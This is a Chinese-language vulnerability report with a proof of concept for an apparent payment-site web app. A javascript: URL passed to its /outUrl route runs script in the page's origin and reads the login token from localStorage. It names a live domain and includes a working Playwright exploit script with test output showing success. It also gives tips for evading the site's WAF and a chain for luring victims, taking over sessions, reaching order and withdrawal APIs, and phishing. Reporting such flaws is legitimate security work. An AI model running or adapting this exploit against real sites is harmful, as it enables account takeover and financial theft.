# 988Pay/808Pay 系 SPA：/outUrl?url= → iframe src → javascript: 同源执行（读 localStorage ACCESS-TOKEN）

## 0. 漏洞面（一句话）
SPA 路由 `/outUrl` 把 query 参数 `url` **原样**写入 `<iframe :src>`，无协议白名单、无同源校验。
`url=javascript:...` 时脚本在该 iframe 内以**父页 origin** 执行 ⇒ 同源 JS 执行。

源码（线上产物）：
```js
// po/assets/OutUrlDetail-BrL_cpsD.js
const i = e().query.url;      // 未做任何 decode/校验/白名单
// template:
<iframe :src="i"></iframe>
```

## 1. 前置条件
- 无需账号、无需 Cookie：`/outUrl` 在 SPA 路由白名单内，匿名可达（HTTP 200 SPA 壳，无 CSP、无 X-Frame-Options）。
- 受害者用 Chrome/移动端内核打开构造链接。
- 仅需一个能直连目标的浏览器（Playwright/Chromium）。

## 2. 直接请求（只能证明路由可达，不能证明执行）
```
GET /outUrl?url=javascript:alert(document.domain) HTTP/1.1
Host: p.yichuanguandao.com
User-Agent: Mozilla/5.0 (Linux; Android 13) Chrome/124 Mobile
```
→ HTTP 200（SPA 壳）。真实效果必须在浏览器里看。

## 3. Playwright 复现脚本（判据：dialog 文本）
```python
#!/usr/bin/env python3
# pip install playwright && playwright install chromium
import sys
from playwright.sync_api import sync_playwright

HOST  = "p.yichuanguandao.com"          # 换目标只改这一行
PAY   = 'javascript:alert(document.domain)'
SEED  = "MARKER-12345"

with sync_playwright() as p:
    b = p.chromium.launch(args=["--no-sandbox", "--proxy-server=direct://",
                                "--proxy-bypass-list=*"])
    ctx = b.new_context(user_agent=("Mozilla/5.0 (Linux; Android 13) AppleWebKit/537.36 "
                                    "(KHTML, like Gecko) Chrome/124 Mobile Safari/537.36"))
    page = ctx.new_page()
    msgs = []
    page.on("dialog", lambda d: (msgs.append(d.message), d.dismiss()))

    # 先落一个标志令牌（模拟已登录受害者）
    page.goto(f"https://{HOST}/outUrl", wait_until="domcontentloaded")
    page.evaluate("localStorage.setItem('ACCESS-TOKEN', %r)" % SEED)

    # ① 同源执行判据
    page.goto(f"https://{HOST}/outUrl?url=javascript:alert(document.domain)",
              wait_until="domcontentloaded")
    page.wait_for_timeout(2500)

    # ② 令牌读取判据
    page.goto(f"https://{HOST}/outUrl?url=javascript:alert(localStorage.getItem('ACCESS-TOKEN'))",
              wait_until="domcontentloaded")
    page.wait_for_timeout(2500)

    print("dialogs :", msgs)
    print("frames  :", [(f.name or "-", f.url) for f in page.frames])
    print("iframe.src:", page.evaluate(
        "()=>{const f=document.querySelector('iframe');return f?f.getAttribute('src'):null}"))

    ok_exec  = any(m.strip() == HOST or m.strip().endswith(HOST) for m in msgs)
    ok_token = SEED in msgs
    print("SAME_ORIGIN_EXEC =", ok_exec, " / READ_ACCESS_TOKEN =", ok_token)
    sys.exit(0 if (ok_exec and ok_token) else 1)
```

实测回显（2026-11-19，p/po 两域 https，po 另含 80 端口）：
```
dialogs : ['p.yichuanguandao.com', 'MARKER-12345']
iframe.src: javascript:alert(localStorage.getItem('ACCESS-TOKEN'))
SAME_ORIGIN_EXEC = True  / READ_ACCESS_TOKEN = True
```
即：脚本获得父域 origin；`localStorage.ACCESS-TOKEN` 是登录态本体
（前端 `DB_ACCESS_TOKEN="ACCESS-TOKEN"`、`hdGetUserToken()` 用它拼 `Authorization: Bearer`
打 `/svc` 全部业务接口），泄露即会话接管。

## 4. 三个层次的判据
| 层 | 现象 | 意义 |
|---|---|---|
| 路由可达 | `GET /outUrl?url=abc` → 200 SPA 壳 | 仅说明入口开放 |
| 同源执行 | dialog = `p.yichuanguandao.com`；iframe.src 为 javascript: 串 | **漏洞成立**（reflected output encoding validation） |
| 会话获取 | 预置 ACCESS-TOKEN 后 dialog = 预置值；`Object.keys(localStorage)` 含 ACCESS-TOKEN | 影响定性为会话接管 |
| 内嵌面 | `url=https://example.com/` → iframe 真加载外站 | 受信域内钓鱼/点击劫持 |

## 5. 失败/常见原因
- **curl 看到 403 就判否**：错。WAF 对 query 里的 `javascript:`/敏感串敏感；且出口 IP 被标记后**带任何 query 的请求都回 "403 Forbidden By WAF"**（实测连 `/login?id=x` 也 403）。换出口 IP，或直接用浏览器复测。
- **payload 带 `document.cookie` 被 403**：EdgeOne WAF 命中敏感串。令牌在 localStorage，不需要 cookie，改用 `localStorage.getItem('ACCESS-TOKEN')`。
- **打开就取 frames 为空**：SPA 未 hydration 完，等 2–5s；`wait_until="networkidle"` 常因长轮询永不到达，用 domcontentloaded + 固定等待。
- **chromium 默认代理**：容器内必须 `--proxy-server=direct:// --proxy-bypass-list=*`，否则拿到的是代理页。

## 6. 利用链（报告口径）
1. 诱导受害者点击 `https://<受信域>/outUrl?url=javascript:<任意同源 JS>`；
2. 脚本以目标域 origin 运行 → 读 `localStorage['ACCESS-TOKEN']`；
3. 用该 token 作 `Authorization: Bearer` 打 `/svc` 加密网关下的业务接口（会员、订单、提现等）；
4. 同时可把 `/outUrl` 当"任意站点内嵌器"，在受信域里渲染钓鱼登录页/点击劫持。

定性：output encoding validation 缺失 → 同源任意 JS 执行 → Bearer 会话令牌窃取（C:H/I:H），可并列为 BFLA/会话接管报告的入口链。